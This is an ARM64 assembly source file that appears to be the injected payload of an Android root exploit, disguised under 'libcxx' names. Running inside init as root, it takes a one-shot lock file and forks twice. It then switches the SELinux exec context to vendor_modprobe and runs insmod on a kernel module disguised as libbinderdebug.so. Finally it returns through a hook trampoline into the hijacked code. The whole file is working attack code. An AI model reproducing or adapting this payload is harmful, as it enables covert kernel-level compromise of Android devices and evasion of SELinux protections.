    .arch armv8-a
    .include "include.inc"

    .global libcxxStart
    .global libcxxData
    .global libcxxLen
    .global libcxxFirstInstCopy
    .data

libcxxData:

mutexFile:
    .asciz "/dev/df"
selinuxCtx:
    .asciz "u:r:vendor_modprobe:s0"
selinuxCtxEnd:
attrExec:
    .asciz "/proc/self/attr/exec"
exePath:
    .asciz "/vendor/bin/insmod"
koTarget:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
    .skip 32, 0
    .balign 4
    .global libcxxKoTargetOff
libcxxKoTargetOff:
    .int koTarget - libcxxData

    .align 4

libcxxStart:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    /* Only proceed if uid == 0 (init context). */
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, shellReturn

    /* Only proceed if tid == 1 (init main thread, default namespace). */
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     shellReturn

    /* One-shot mutex: openat(AT_FDCWD, "/dev/df", O_CREAT|O_EXCL|O_CLOEXEC, 0).
     * Fails if /dev/df exists, preventing re-entry. */
    mov     x0, -100
    adr     x1, mutexFile
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, shellReturn

    sub     sp, sp, 16

    mov     x8, SYS_gettid
    svc     0
    str     w0, [sp, 8]

    /* clone(CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD, ...) */
    mov     x8, SYS_clone
    add     x4, sp, 8
    mov     x3, xzr
    mov     x2, xzr
    mov     x1, xzr
    movl    x0, (CLONE_CHILD_SETTID | CLONE_CHILD_CLEARTID | SIGCHLD)
    svc     0
    str     w0, [sp, 8]
    add     sp, sp, 16

    /* Parent returns to init immediately. */
    cbnz    w0, shellReturn

    /* Worker child: fork grandchild that does the insmod. */
    sub     sp, sp, 32
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, workerExit

    /* Grandchild: set SELinux exec context to vendor_modprobe. */
    mov     x0, -100
    adr     x1, attrExec
    movl    x2, (O_WRONLY|O_CLOEXEC)
    mov     x8, #SYS_openat
    svc     0
    adr     x1, selinuxCtx
    mov     x2, selinuxCtxEnd - selinuxCtx
    mov     x8, #SYS_write
    svc     0

    /* execve("/vendor/bin/insmod", [insmod, ko_path, NULL], NULL) */
    adr     x1, exePath
    str     x1, [sp]
    adr     x1, koTarget
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exePath
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0

workerExit:
    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

shellReturn:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxxFirstInstCopy:
    stp     x29, x30, [sp, #-32]!
    b       shellEnd
shellEnd:

libcxxEnd:
libcxxLen:
    .word libcxxEnd - libcxxData
